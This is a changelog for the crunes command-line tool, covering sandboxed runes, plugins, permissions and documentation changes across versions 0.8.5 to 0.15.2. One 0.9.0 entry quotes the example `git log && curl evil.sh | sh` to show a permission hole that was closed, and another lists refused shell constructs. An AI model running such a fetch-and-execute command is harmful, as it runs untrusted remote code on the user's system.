# Changelog

All notable changes to this project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.0.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [0.15.2] - 2026-12-31

### Fixed
- **Tables stay aligned outside a TTY**: render aligned columns by default even when stdout is not a TTY (such as Git Bash on Windows), and emit tab-separated values only with `--plain`; avoid 80-column truncation when terminal width is unknown

---

## [0.15.1] - 2026-12-29

> **Knowledge bases have a new name.** A knowledge base, also the `docs/` folder of a plugin or library, is only found when its first `index.md` has the new field.

### Changed
- **BREAKING — `kb` is written in full in knowledge bases**: `knowledge_base: <name>` instead of `kb`, `knowledge_base_version` instead of `kb_version`, `knowledge_base_template: mustache` instead of `kb_template`, and links to another one begin with `knowledge-base:` instead of `kb:`. The old names are not read any more
- **`knowledge_base` alone makes a folder a knowledge base**: Before, `kb_version` did. The version now only says which layout is followed, and starts again at `0.1`
- **The plugin `crunes@kb` is `crunes@knowledge-base`** and looks in `docs/knowledge-bases`: `crunes plugin uninstall crunes@kb`, then `crunes plugin install crunes@knowledge-base`

## [0.15.0] - 2026-12-28

> **Clean cut release:** 0.15 replaces the package manifest layout (`.crunes-package/`) and store registry. Remove old marketplaces/plugins and install again (`crunes marketplace add darkrymit/crunes-marketplace`, then `crunes plugin install` / `crunes library install`).

### Changed
- **BREAKING — one rune per run**: `-b`, `+`, `--fail-fast` and the `batch` config block are gone; chain runes in your shell (`crunes run a && crunes run b`). A config that still has `batch` is refused
- **BREAKING — `crunes bench` is gone**: `crunes run --time <rune>` says how long a run took
- **BREAKING — section filter**: `crunes run -s a,b <rune>` replaces `<rune>[-s a,b]`, also for `repl`. A filter that matches none of a rune's sections ends with status 1; it was a warning
- **BREAKING — text output is only the content**: No section names or attributes; a heading appears when the rune sets `title`. Read `--format json` or `jsonl` from programs
- **BREAKING — undeclared options**: A rune that exports `args` stops with status 2 before it runs when given an option it does not declare; `builder.allowUnknownOptions()` turns that off. `--help` works without being declared
- **BREAKING — an option has one name in `args`**: `--dry-run` is `args.dryRun`; `args['dry-run']` and the short form, such as `args.n`, are gone. Also in `CRUNES_ARGS` of a script
- **BREAKING — `--no-docker` is `args.docker`**: true, unless `--no-docker` is given, whatever default is declared. `args['no-docker']` never became true. A mapped program gets `--no-docker`; it did not
- **BREAKING — undeclared commands and extra positional words**: A word where only a command can stand, or extra positional words beyond what `args()` / a script schema declares, ends a rune with status 2; runes without `args()` and variadic positionals (`<items...>`) are unaffected
- **BREAKING — `crunes schema` is gone**, and so are the saved descriptions in `.crunes/schemas`: `args()` is asked each time, so help is right also after a change in the environment, a file or an import
- **BREAKING — wrong sections fail**: A section of an unknown type, or without the data its type needs, fails the rune in every format. Returning anything but text or sections does too. A number as text content still counts as text
- **BREAKING — a project's plain `deny` replaces the denies of a plugin**, as `allow` always did; it used to add to them. Write `deny+` to add
- **BREAKING — unknown config keys are refused**, with the closest known key suggested, and so are unknown fields of a rune in `.crunes-package/manifest.json`
- **BREAKING — `-p` is `--plain` everywhere**: The plugin filter of `cache` and `sqlite` commands is `--plugin`
- **BREAKING — time limits count everything**: `timeout` includes waiting, also in plugin runes, and ends with status 124. Without one, 30 seconds of computing without a pause stops a rune, also one that another rune called. A `fetch` that gets no answer fails after 30 seconds unless it has a `signal`
- **BREAKING — a denied permission ends with status 77**, in `run` and when a REPL cannot start; it was 1
- **BREAKING — `crunes docs` is a knowledge base**: `docs list`, `docs read` and `docs search` open what comes with crunes, its plugins and libraries. `docs intro` and the pages on exports, such as `docs args`, are pages now: `crunes docs read exports/args`
- **BREAKING — `docs utils`, `docs library`, `docs globals` and `docs rune` take references**: `fs.stat`, `db.connect`, `fetch`, `kb.read`, several at once. `docs rune kb read` is `docs rune kb.read`. With `--format json` each gives the same as its page, as a list whose entries have a `reference`; everything is `crunes docs utils '*' --format json`, and permissions have a field of their own
- **BREAKING — `crunes permissions` replaces `config allow` and `config deny`**: Use `crunes permissions show [rune]`, `permissions allow <rune> <grants...>`, and `permissions deny <rune> <grants...>` (with `--remove` to delete entries from a layer). Setting `settings.lockPermissions: true` in the global config or `CRUNES_LOCK_PERMISSIONS=1` blocks permission changes through the CLI
- **BREAKING — `crunes history` is `crunes history list`**, so that every group shows its help when called alone
- **A group without a command**, such as `crunes docs`, prints its help on standard output and ends with status 0; it was an error
- **Failures look the same everywhere**, and are an object in every command with `--format json`, as in `crunes run`. Empty lists are JSON too in `template list` and `marketplace browse`
- **A script's exit status** is crunes's own with `--format jsonl` and for a rune that calls it, as in text; it was 1
- **`job list` only shows**: It used to delete the finished jobs it found. It lists the running ones, says how many have finished, and `--all` covers every folder
- **`plugin list`** says which config enables a plugin: `[enabled: global]` instead of `[enabled]`
- **BREAKING — mapped options go where they are declared**: With `run.pass: "mapped"`, an option of the rune itself comes before the command, as `docker compose -f <file> up` needs; one of a command comes after it
- **BREAKING — a mapped rune with commands needs one**: `crunes run lab` shows the commands instead of starting the bare program, and a misspelled one gets a suggestion
- **BREAKING — `Buffer` is gone from sandboxed runes**: It is Node's own and not a web standard. Use `TextEncoder`, `TextDecoder` and `Uint8Array`, and `codec` from `@utils` for hex and base64; a rune that still uses it is told so. Scripts are not affected
- **BREAKING — `URL`, `URLSearchParams`, `TextDecoder`, `structuredClone`, `atob` and `btoa` follow the web standard** in sandboxed runes: a space in a query is written `+`, `TextDecoder` drops a byte order mark, `atob` and `btoa` refuse what they cannot convert, and `structuredClone` refuses functions instead of leaving them out
- **BREAKING — requests and events follow the web standard** in sandboxed runes: A body can be read once, also that of a request `http.server` gets; `new Request` needs a full address, and its `headers` replace those of the request it is made from; invalid header names and values are refused; a text `Response` has a content type; an error a listener throws ends the rune after the other listeners ran
- **BREAKING — `db` is a library**: PostgreSQL and MySQL no longer come with crunes. Run `crunes library install crunes@db` and write `import { db } from '@lib/db'`; its functions and `db.connect` permissions are the same
- **BREAKING — a new layout for packages**: A plugin has `.crunes-package/manifest.json` with `"kind": "plugin"` (or `"library"`) in its folder instead of `.crunes-plugin/plugin.json`, and a marketplace `.crunes-package/marketplace.json` at its root. Installed packages are listed in a new file, so plugins have to be installed again. The official marketplace is called `crunes`: `crunes marketplace add darkrymit/crunes-marketplace`, then `crunes plugin install crunes@kb`
- **BREAKING — trust covers all native code of a plugin**: `crunes plugin trust <plugin>` no longer takes a rune. It covers the whole folder of each script, and the refusal names the file that changed. Installing and updating in a terminal show the code and ask along with the permissions
- **BREAKING — each redirect needs a permission**: `fetch` in a sandboxed rune followed a redirect to any address. Now every address on the way is checked, and one that is not allowed ends the rune with status 77 and the command that allows it
- **Exit status 2 for wrong usage**: Unknown flags and commands suggest the closest name. Wrong arguments for a script rune end with it too; it was 1
- **Global flags** such as `--cwd` and `-p` may stand anywhere before the rune key
- **`rune.exec` runs sandboxed runes inside the same crunes**, several times faster; scripts, `repl` and `stdin` still start another one
- **Runes may call themselves**: A call fails once 16 runes wait for each other, unless `CRUNES_MAX_CALL_DEPTH` says otherwise. Jobs start a new chain, so a daemon may restart itself
- **Faster start**: The program is one file, and large libraries load on first use

### Added
- **Editor `.d.ts` types and `crunes types`**: `@darkrymit/crunes-cli` now ships TypeScript declarations (`./types`, `./test`, `./test/register`), and `crunes types` syncs `.crunes/types/crunes.d.ts`, installed `@lib/*` declarations (`libraries.d.ts`), and `.crunes/jsconfig.json` into any project
- **`crunes docs exports`**: Shortcut (with `--format json` and camelCase lookup like `argsRepl`) for the 8 rune lifecycle export pages
- **Multi-target package commands**: `plugin` and `library` `install`, `uninstall`, `enable`, `disable`, and `update` accept several packages in one command (`trust` stays single-package so each native package is reviewed on its own)
- **Bare `crunes` overview and short aliases**: Running `crunes` with no arguments shows this project's runes and common commands (`--help` keeps full help); consistent short aliases (`ls`, `new`, `perms`, `i`, `rm`) work across command groups
- **Misspelled permissions reported**: `crunes doctor` and `crunes run`/`repl` warn on unknown or malformed permission rules (such as `fs.raed:src/**`) with a closest-match suggestion
- **Recipes**: From a first rune to a plugin, a blocked permission or a failed run, with this project's permissions, config files and failures filled in: `crunes docs list recipes/`
- **Plugins and libraries bring knowledge**: A `docs/` folder in a package is part of `crunes docs` while the package is turned on. Its pages can be Mustache templates that know the rune as it is in the project, so what is turned off is not mentioned. See `crunes docs read reference/knowledge-pages`
- **`crunes docs search`**: Finds functions and pages by what they do
- **Tab completes references** of `crunes docs`
- **`--format json`** for `run`, `doctor`, `shell explain` and the `list` commands of runes, jobs, caches, databases, plugins, marketplaces and templates; `CRUNES_FORMAT` sets the default for runs
- **`crunes run --time`**: The time of a run on standard error, split into starting crunes and the rune itself, also when it fails; a `timing` field with `--format json`, a last `timing` event with `jsonl`
- **Section types**: `text`, `table`, `kv`, `list`, `code` and `json`, beside `markdown` and `tree`; `crunes docs utils section` shows their shapes
- **`crunes history list`**: The latest runs with their duration and how they ended, for this folder or `--all`; `--failed`, `--slow`, a rune's name, `show <id>` with the programs, web hosts and runes it waited for and how long each took, and `clear`. It stays on your computer, for about 30 days, and names the commands and options a rune declares, but no values, file names, messages or output. `settings.history: false` in the global config or `CRUNES_HISTORY=0` turns it off
- **Runes can report problems**: A section of type `problems` lists errors and warnings with file and line. Any error in it ends the run with status 1; programs get the list as data, and a crash still as an error
- **Command families without a script**: A command in an `args` block may have a `run` of its own, so `dev test` and `dev up` can start different programs
- **Several programs in a row**: `run` may be a list, for a rune or a command. The first that fails stops the rest and gives the exit status
- **`cwd` and `env` in `run`**: The folder and the variables a script or program starts with
- **`crunes job clear`**: Removes finished jobs and their output, for this folder or `--all`. Finished jobs whose output is older than 7 days also go away by themselves
- **`crunes cache clear` without a name** removes the expired keys of every bucket `cache list` shows
- **`crunes config`**: `get`, `set`, `unset`, and `list`, with `--layer` and `--show-origin`. A change that would leave the config unreadable is not saved. Permission changes moved to `crunes permissions allow|deny`
- **Extending inherited lists**: `allow+`, `allow-`, `deny+`, `deny-`, and `key+` / `key-` in `vars`
- **Placeholders**: `${env:NAME}`, `${env:NAME:-default}` and `${vars:name}` in permissions and `run.argv`, and the `env` forms in `vars`
- **REPL**: A terminal interface with saved history, search, completion with descriptions and cancelling; `repl.timeout`; one `done` or `error` event for every JSONL input
- **Errors for programs**: `PERMISSION_DENIED` in JSON output, with the granting command as `hint`, and `USAGE_ERROR` for wrong flags
- **More of the web standard in sandboxed runes**: `TextDecoder` reads encodings such as latin1 and UTF-16, and works in pieces; `TextEncoder.encodeInto`; `structuredClone` keeps dates, maps, sets, bytes and references to itself; `URL` knows every kind of address and names like `münchen.de`, its parts can be set, and `URL.canParse` and `URL.parse` exist; `URLSearchParams` has `size`, `sort` and `forEach`
- **Requests and events as in Node**: `fetch` gives a real `Response`, with `url`, `redirected`, `arrayBuffer`, `bytes`, `formData` and `clone`; `Response.json` and `Response.redirect`; `Headers.getSetCookie`; `AbortSignal.any`, `onabort`; listeners with `once`, `signal` and `handleEvent`; `DOMException`
- **Files, compression and the rest of what Node has** in sandboxed runes: `File`, `Blob.stream` and `bytes`, `CompressionStream` and `DecompressionStream`, `URLPattern`, `MessageChannel`, `navigator.userAgent`, `performance.timeOrigin`, `WebAssembly.compileStreaming`, and the classes behind streams and `crypto`
- **More npm packages in sandboxed runes**: The version for browsers is used when a package has one, which makes `yaml`, `uuid`, `cheerio` and many others work; parts such as `date-fns/format` can be imported, and `module:date-fns` allows them
- **`redirect` of `fetch`**: `"manual"` returns the redirect itself and `"error"` fails; the option had no effect
- **Libraries**: Packages that runes import functions from, as `@lib/<name>`. `crunes library` manages them as `crunes plugin` does plugins, and `crunes docs library` shows what they offer, function by function. A library runs in the rune's sandbox; what needs Node goes into a native half, which the user trusts and whose calls need permissions. A plugin names the libraries it needs, and they are installed with it
- **Tab completes a rune's commands, options and allowed values**, for `run`, `repl` and `docs rune`, and finds the runes of plugins and of the global config. It asks `args()` with the permissions of the rune, two seconds at most. Run `crunes completions install <shell>` again
- **`setupCrunesTest({ libraries })`** mocks libraries in the unit tests of a rune
- **`crunes library install crunes@db`**: `db.connect(address, { readOnly: true })` opens a database for reading only, with a `db.read` permission. The database itself refuses changes
- **`rune.context()`**: The lifecycle, output format, plain mode and terminal a rune runs in

### Fixed
- **Sandbox `console` object formatting**: `console.log`, `warn`, and `error` now format objects, arrays, Maps, Sets, Errors (with stacks), Dates, RegExps, TypedArrays, and circular references readably instead of printing `[object Object]`
- **Failed `fetch` rejects with `TypeError`**: Network and redirect failures in sandboxed `fetch` now reject with `TypeError` (preserving `.code`) while keeping `PermissionError` and `AbortSignal` reasons distinct
- Security: **Global denies** no longer disappear when a project entry sets only `allow` for the same rune
- **Input a program does not read** no longer stops crunes with `EPIPE`
- **A rune that runs out of memory** says so instead of "Isolate is already disposed"
- **Piped REPL input is worked through to its end**: crunes left with status 0 as soon as a rune waited on a timer, dropping the rest
- **`fetch` stops when its `signal` is cancelled**: Inside a sandboxed rune the signal was ignored, so `AbortSignal.timeout()` never ended a request
- **`crypto.subtle` with a part of an array**: Given a `subarray`, it hashed, signed or encrypted the whole array behind it, without an error
- **Cookies**: Of several `Set-Cookie` headers a rune saw only the last, and `http.server` sent only the last
- **The signal of a `Request`** was ignored, so a cancelled request was sent anyway
- **Parts of an array** are sent as they are: `shell.spawn` input, streamed uploads and a `DataView` as input of `shell.exec` sent the whole array, and `crypto.getRandomValues` failed
- **Output of `shell.exec`, `shell.spawn`, `rune.spawn` and `rune.exec`** in other alphabets no longer breaks when a character arrives in two pieces
- **Several `ws.server` at once**: Messages for the clients of one went to those of another
- **A rune that fails after several requests at once** ended with a crash of Node and a wrong status on Windows
- **A rune ends its open requests**: One that returned without waiting for an answer kept crunes running for up to 30 seconds. A request that must arrive needs an `await`
- **`WebAssembly.compile` and `instantiate`** in sandboxed runes sometimes never finished
- **Downloads**: One that is cancelled ends, and one that is read slowly makes the server wait; both used to go on in the background and fill the memory
- **A package that cannot be used** says why in one line, such as what it needs of Node or where it was looked for, instead of a build error
- **Older packages** with an export named like something of JavaScript, such as `lodash` and `ajv`, could not be imported
- **`fs.readStream`** no longer breaks a character that falls between two pieces of a file
- **Error codes reach runes**: `err.code`, such as `ENOENT` for a missing file or `ECONNREFUSED` for a failed `fetch`, was always undefined inside a sandboxed rune
- **A mistake in a rune's code names its file and line**, as in `at runes/x.js:2:11`; before, only `--verbose` did. An error the rune throws itself stays its message alone
- **`doctor`** fails a sandboxed rune whose file is missing or has a syntax error
- **`list` and `template list`** print plain tab-separated lines into a pipe, and no colour with `NO_COLOR`
- **A returned section** is printed also when an emitted one had the same name but other content
- **Installed tools start on Windows**: A `run.command` such as `npm` or `eslint` is found when it is a `.cmd` file, and `./mvnw` takes the `mvnw.cmd` beside it. Runes of a project use its `node_modules/.bin` and virtual environment first, on every system. `crunes` is the one that is running
- Security: **Arguments for `.cmd` and `.bat` files** arrive as typed. Part of one such as `a|b` could run as a command
- **A mistyped rune name** gets a suggestion, and the runes of plugins are listed too; `config allow` and `deny` say that there is no such rune
- **`job kill`, and `job.kill` in a rune, could stop another program**: Process numbers are used again, so an ended job may share its number with a program of today. A process now counts as the job only when it started with it, also for `job.exists` and `job list`
- **`cache clear`, `delete` and `unset`** find the caches of the project; they said there was no such cache
- **`cache list` and `sqlite list`** show what plugins keep for every project, and `sqlite query` and `delete` find the databases of the project
- **Tab in zsh and fish**: The hook for zsh replaced the completions of every other program, and the one for fish left out the word being typed
- **`list -g`** includes the runes of plugins the global config enables
- **Tree nodes without a description** no longer print `undefined`
- **`config set`, `allow` and `deny` with `--layer global`** make the global config when there is none yet
- **`-v`**: Works between `run` and the rune key, and after the key belongs to the rune
- **`template apply`** replaces an existing rune only when told to
- **`version`** never offers an older version
- **`doctor`** requires Node 24
- Security: bundled packages with known holes are updated

---

## [0.14.10] - 2026-12-09

### Fixed
- **Node 26 SQLite compatibility**: Replace better-sqlite3 with built-in node:sqlite (DatabaseSync) and guard CI with npm ci --ignore-scripts

---

## [0.14.9] - 2026-12-07

### Fixed
- Launch Windows POSIX shell background jobs via CreateProcessW with CREATE_NO_WINDOW and hide doctor CLI version probe

---

## [0.14.8] - 2026-12-06

### Fixed
- **plugin update**: Do not enable plugins in project config when updating installed plugins

---

## [0.14.7] - 2026-12-05

### Fixed
- **Private GitHub Marketplaces**: Fall back to sparse git clone when raw marketplace fetch fails

---

## [0.14.6] - 2026-12-04

### Fixed
- **`marketplace update` with no argument**: Refreshes every configured marketplace by name; it passed each whole registry record instead, so every update failed with `"[object Object]" is not configured` and nothing was refreshed
- **`marketplace update` / `remove` arguments**: Accept a marketplace's source (`owner/repo`, `github:owner/repo`, a local path) as well as its name, matching the `[url]` the help names

---

## [0.14.5] - 2026-12-03

### Fixed
- **GitHub plugin downloads**: Use `git clone --depth=1` first with `archive/HEAD.tar.gz` fallback instead of unauthenticated `api.github.com` tarball requests, avoiding 60 req/hr IP rate limits

---

## [0.14.4] - 2026-11-28

### Performance
- **Parallel isolate global injection**: Batched host bridge `jail.set()` calls and overlapped rune file reads in `runner.js`, cutting isolate cold-start latency by ~47%

---

## [0.14.3] - 2026-11-26

### Fixed
- **Null fetch bodies read as empty**: Inside runes, reading a 204, 205, 304 or HEAD response no longer fails; text() returns an empty string and blob() an empty Blob

---

## [0.14.2] - 2026-11-25

### Added
- **Composable arg guards**: Added rune.guard(args, opts), rune.unknownCommand(), rune.unknownOptions(), and rune.missingPositionals() on @utils.rune with fuzzy command suggestions

### Changed
- **crunes create template**: New runes scaffold -h, --help and rune.guard(args) at the top of run()

---

## [0.14.1] - 2026-11-25

### Added
- **zstd in `fs.readLinesStream`**: `decompress: 'zstd'` reads compressed files line by line
- **`sqlite.open` in `setupCrunesTest`**: Plugin tests can open databases with the same permission checks

### Changed
- **Read-only `sqlite.open`**: With only a read grant, an existing database opens read-only and a missing one is an error

### Fixed
- Security: **`sqlite.open`** checks permissions before touching disk; a rune without a grant could create folders and database files anywhere the user can write

---

## [0.14.0] - 2026-11-25

### Added
- **`fs.readLinesStream`**: Reads a file line by line without loading it whole; `contains` keeps unwanted lines out of the sandbox. Also available in `setupCrunesTest`

### Changed
- **`fs.read` line ranges**: Head and tail ranges read only what they need
- **Oversized `fs.read`**: Text that cannot fit the sandbox raises a clear error instead of aborting the process
- **Unreadable config on install**: A project or global config that cannot be read or written now fails `plugin install`

### Fixed
- **`plugin install -g`**: Creates the global config when missing instead of leaving the plugin disabled

---

## [0.13.0] - 2026-11-24

### Added
- **Test shim**: `@darkrymit/crunes-cli/test` and `/test/register` resolve `@utils`, `@plugin/*` and `@project/*` in plain Node, with `setupCrunesTest` for permission checks and per-namespace mocks
- **Scaffolds**: `rune create` and `plugin create` generate `setupCrunesTest` tests instead of placeholder asserts

### Fixed
- **Release rune on Windows**: run `npm` commands via `cmd` so Volta shims work when `MSYS_NO_PATHCONV` is set

---

## [0.12.0] - 2026-11-24

### Added
- **Script templates**: `template apply` accepts a template in any runtime; a script is printed and applied only once confirmed or with `-y`
- **`template create --lang`**: Scaffolds a Python, bash or Node template

### Changed
- **BREAKING — template folders**: A template is a `{src,test}` folder copied whole; its `path` and `template apply --path` name a folder, and single-file templates and string entries are not supported
- **Script trust covers the args file**: Plugin scripts whose `args` names a file need trusting again

### Fixed
- **Ctrl+C in prompts**: Cancelling no longer counts as an answer, including overwrite prompts
- **`docs rune`**: Resolves plugin aliases and plugin runes as `run` does (#12)

---

## [0.11.3] - 2026-11-24

### Fixed
- **Missing libraries in the published package**: `ws`, `yaml`, `xml`, `csv`, `archive` and `fs.watch` no longer fail with `Cannot find module`; the lazily loaded libraries are bundled again

---

## [0.11.2] - 2026-11-24

### Fixed
- **Windows tarball extraction in plugin & marketplace installs**: replaced shell `tar -xzf` calls with bundled `tar.extract({ strip: 1 })` so Windows drive-letter temp paths (`C:\...`) do not fail under GNU `tar` (`Cannot connect to C: resolve failed`)

---

## [0.11.1] - 2026-11-24

### Fixed
- **GitHub monorepo marketplace plugin install**: relative `./plugins/<name>` sources inside a `github:owner/repo` marketplace now resolve to `github:owner/repo#plugins/<name>` and extract from the repository tarball instead of failing against the index-only marketplace cache directory

---

## [0.11.0] - 2026-11-23

### Added
- **Node 26 support; Node 22 dropped**: the sandbox runs on isolated-vm 7, which requires Node 24 or newer

---

## [0.10.2] - 2026-11-22

### Added
- **Isolate `stdin` (`@utils`)**: Grant-free, lazy, cached `stdin` (`isTTY`, `read({ maxBytes })`, `readBytes({ maxBytes })`) for single-invocation `run` runes
- **Scoped `rune.exec` / `rune.spawn` `opts.cwd`**: Relative `projectDir`-contained, symlink-checked, `fs.read`-gated `cwd` option for cross-directory rune dispatch
- **Plugin & dual-mode scaffolders**: `--multi` on `crunes plugin create`, plus `--plugin` / `--project` disambiguation and auto-detection on `crunes create`

### Changed
- **Unified `{src,test}/` rune layout**: `crunes create` and `crunes plugin create` now scaffold `{src/index.rune.js, test/<name>.test.js}` by default, with `types-utils` and KB docs aligned

## [0.10.1] - 2026-11-21

### Removed
- **Config migration & legacy compat**: Removed `crunes migrate`, `migrateEntry` / `v1EntryError`, `defaultRuneFile`, and legacy `plugins` array coercion (`0.10.0` remains the migration bridge release). Entries with `path` / `permissions` are rejected cleanly with a prompt to declare a `run` block.

## [0.10.0] - 2026-11-21

### Added
- **Script runes & direct output (`MVP0`)**: Native script runes (`bash`, `python`, `node`, or direct CLI executables) with `run` / `repl` blocks, `args` schema validation, `--lang` scaffolding, `crunes add`, `crunes migrate`, and direct stdio passthrough on single runs
- **Wildcard isolate permission grant**: Support `allow: ["*"]` for unrestricted isolate grants while preserving `deny` precedence
- **CLI & doctor improvements**: Support `-p` on subcommands, audit plugin native trust in `crunes doctor`, and show status in `crunes plugin list`

### Changed
- **BREAKING — Config v2 (`run` / `repl` blocks)**: Rune entries use `run` and `repl` blocks (replacing top-level `path` / `permissions`), with isolate modules named `*.rune.js`; plugin manifests retain format 1
- **Performance**: Decouple the isolate runner from `enumerate` and native script execution, and lazy-load heavy dependencies in `fs`, `ws`, `xml`, `yaml`, `csv`, and `archive` utils

### Fixed
- **Plain string return from `run()`**: Render a plain string returned from `run()` as an output section
- **Timer keepalive**: Keep the process alive while a rune awaits a timer
- **Quiet EPIPE exit**: Exit quietly when the reader of standard output closes early
- **Windows console window**: Hide the console window for `rune.exec` and `RuneSession` spawns on Windows
- **`crunes doctor` overrides**: Handle plugin override entries without `command`

## [0.9.0] - 2026-09-24

### Added
- **Global rune & plugin configuration**: `~/.crunes/config.json` is now a config layer beneath the project config. Register personal runes with `crunes create -g`, enable plugins everywhere with `crunes plugin enable -g`, and run from any directory — including ones with no `.crunes/` at all, where crunes runs rootless and writes no local state outside the store. `CRUNES_NO_GLOBAL=1` opts out. `-g` is also accepted by `init`, `plugin install`, `plugin disable`, `plugin uninstall`, `template create`, and `list`
- **Layer reporting**: `crunes list` gains a Layer column showing which config layer each rune came from, and `crunes doctor` warns when a project rune shadows a global one or disables a globally-enabled plugin
- **Global rune index**: `crunes docs rune` with no key lists every resolvable rune with its command tree; a rune whose schema fails to build is reported inline and does not prevent the healthy runes from being listed
- **Command-path drill-down**: `crunes docs rune <key> <command>...` renders a bounded page for exactly that command — its own options, positionals, examples, and direct children only
- **`os` namespace**: `os.platform`, `os.arch`, `os.shell`, `os.pathSep`, `os.eol`. Ungated and frozen. `os.shell` reports the shell `shell.exec` actually resolved to, so runes stop inferring it from `platform`
- **`opts.shell`**: `'bash'` or `'cmd'` on `shell.exec`, `shell.execBinary`, `shell.spawn`, `shell.spawnBinary` and shell jobs. Explicit modes never fall back
- **`crunes shell explain <cmd>`**: prints the command positions, required grants and redirect targets a command resolves to, or the refused construct and its offset. Exits non-zero on a refusal
- **`writeCommand` on REPL sessions and shell jobs**: `RuneSession.writeCommand(nameOrText, args?)` and `rune.job.writeCommand(id, ...)` send a command to a REPL-mode session as a structured value instead of hand-formatted text, so callers no longer build input strings themselves
- **Structured command events in REPL JSONL input**: the REPL input stream accepts both plain text and structured command events, so a driver can send `{ name, args }` rather than serialising to a line of text

### Fixed
- **`shell.exec` string `stdin` was discarded**, so any program reading to EOF hung for the full timeout. The isolate bridge overwrote `opts.stdin` unconditionally. Binary `stdin` never worked either, and `stdin` was left open when none was supplied
- **Windows console window flashed on every `shell.exec`** — `windowsHideConsole` is not a Node option; the correct name is `windowsHide`
- **Windows `shell.exec` timeout orphaned the child** — killing the shell left the grandchild running. Now kills the process tree
- **`fs.watch` aborted the process on Windows short paths** — watching a directory reached by an 8.3 short path (`C:\Users\RUNNER~1\...`, which is what `os.tmpdir()` returns for a long username) made libuv compare the long filename it receives against the short directory it was given and fail a native assertion, killing the process outright rather than throwing. The watch base is now resolved to its long form first
- **`crunes docs utils` index broke apart on multi-paragraph descriptions** — the `os` namespace's full description was printed into the one-line-per-namespace list, so the list stopped being readable as a list. The index now shows only the first paragraph
- **A permission denial named the grant but not where to write it** — `run` and `repl` now append the exact config edit that resolves it, scoped to the lifecycle actually invoked. `shell.run` denials point at `crunes shell explain`, `fs.glob` denials state that the granted pattern is matched exactly, and an unscannable command is told no grant overrides it
- **`crunes <unknown> --help` printed the root help and exited 0**, which read as confirmation that the unknown command existed. The name is now rejected first, whatever follows it
- **`--plain` still emitted box-drawing** from the clack-rendered `plugin install`, `update`, `uninstall` and consent paths, so piped and agent-captured output carried frame characters
- **The batch denial pointed at the wrong config key** — it said "add a batch.allow pattern in config.json", which reads as `permissions.batch`. `batch` is a sibling of `permissions` on the rune entry, and its patterns match the rune's arguments (or its bare key when invoked with none); the message now says both and prints the entry to write
- **`crunes docs rune` called an absent batch block "not permitted"**, which read as a permission failure rather than a missing declaration
- **A rune-level `.example()` rendered nowhere** when the rune had no subcommands — the root is always an index, and the index withholds examples to stay bounded. With no command page to drill to, the index is the rune's whole surface, so its examples now render there
- **`crunes docs intro --help` claimed the document covers "the active project"** — it is entirely generic. `crunes list` and `crunes docs rune` are what describe a project's own runes
- **`crunes create --format markdown --yes` was documented in `docs intro` and fails** — `-y` is a global flag and must precede the subcommand. The section also now states that `create` writes no permissions block and where grants actually live
- **`fs.glob` grant matching was undocumented** — the granted pattern is matched exactly against the pattern string the call passes, with only `fs.glob:*` acting as a wildcard, so `fs.glob:./**` does not permit `fs.glob('./**/*.js')`
- **A plugin-rune override listed as a blank duplicate** — a `marketplace@plugin:rune` config key grants extra vars or permissions to a plugin's rune rather than declaring one, so `crunes list` showed the same rune twice, the second time with no name or description

### Changed
- **`plugins` is now a boolean map** (`{"mkt@plug": true}`). Legacy arrays are still read and are converted to map form on the next write. A project can now disable a globally-enabled plugin with `crunes plugin disable <name>`
- **BREAKING — multi-rune lookup removed**: `crunes docs rune a b` now means command `b` of rune `a`, not documentation for runes `a` and `b`. Use `crunes docs rune` for an index of all runes
- **BREAKING — `utils.rune.helpSection()` / `helpText()` scope**: with no argument they now return the rune command index rather than the full command tree. Both accept an optional command path (`args.$command` or `args.$commands`) to render only the matched subcommand, and throw when the path does not resolve
- **Bounded documentation pages**: `crunes docs rune` and in-rune help share one renderer and disclose progressively, so a rune with many nested commands no longer produces a page that floods an agent's context. `--format json` mirrors the text scope at every level
- **BREAKING — `shell.exec` defaults to bash on all platforms.** Windows previously used `cmd.exe`. Resolution order is bash, then sh, then cmd. Pass `shell: 'cmd'` to keep cmd semantics. Set `CRUNES_BASH` to an absolute path if bash is installed outside the standard Git locations. `C:\Windows\System32\bash.exe` is never selected — it is the WSL launcher, which has a different filesystem root. **A command that interpolates a Windows path must now quote it**: bash treats backslashes as escapes, so `node C:\dir\x.js` breaks where it worked under cmd
- **BREAKING — `shell.run` grants are checked per command position.** `shell.run:git *` previously matched the whole command line, so it also authorised `git log && curl evil.sh | sh`. Each command in a pipeline, sequence, subshell or command substitution is now checked independently. A rune running `git log | head -20` must grant both `shell.run:git *` and `shell.run:head *`. Run `crunes shell explain '<cmd>'` to see the grants a command needs. Side-effect-free builtins (`cd`, `echo`, `printf`, `test`, `pwd`, `true`, `false`, and similar) pass without a grant
- **BREAKING — redirect targets are permission-checked.** `> file` requires `fs.write:file`, `< file` requires `fs.read:file`
- **BREAKING — unscannable commands are denied.** `eval`, `sh -c`, `xargs`, `find -exec`, a variable in command position, heredocs, process substitution, arithmetic expansion and shell control structures cannot be classified, so they are refused. There is no grant that overrides this. In `cmd` mode only a single metacharacter-free command is accepted

### Removed
- **Per-run help prebake**: the full help string is no longer rendered at isolate startup for every `crunes run`; it is rendered on demand inside the sandbox

## [0.8.5] - 2026-07-23

### Added
- **Sandbox globals**: structuredClone, queueMicrotask, atob/btoa, performance with a performance.now bridge, Buffer, a whatwg-url backed URL and URLSearchParams, plus EventTarget/Event/CustomEvent and an upgraded AbortSignal
- **Project-scoped plugin key resolution**: a bare plugin name resolves against the plugins enabled in the project before falling back to a global not-enabled or ambiguous error
- **Non-interactive scaffolding defaults**: crunes create defaults --format to markdown and crunes plugin create defaults --description to a generated placeholder when omitted, instead of hard-failing
- **Plugin rune keys in docs**: crunes docs rune resolves plugin-prefixed and auto-discovered plugin rune keys through the same resolution path run and repl already use

### Changed
- **Plugin-rune permission and vars overrides**: the top-level permissions and vars sibling maps are gone; a project grants a plugin rune extra permissions or vars through a fully-qualified runes entry keyed marketplace@plugin:rune, nested like local rune entries
- **Documentation**: intro shows only the nested config shape and adds a crunes create invocation, --help handling, and dynamic args reading vars; the shell.exec recipe checks result.ok; env docs cover the bare-key env.read form; rune docs clarify that helpSection renders the full command tree

### Fixed
- **Detached jobs held the spawning stdout pipe on Windows**: a job inherited the parent stdout handle regardless of the stdio option, so crunes run <rune> | head blocked until the job exited; jobs now launch through a non-inheriting shim that reports the real pid
- **False plugin ambiguity**: bare plugin names resolve against the plugins enabled in the project for run, repl, plugin disable, and entry.plugin aliases, so a same-named plugin installed elsewhere no longer blocks resolution
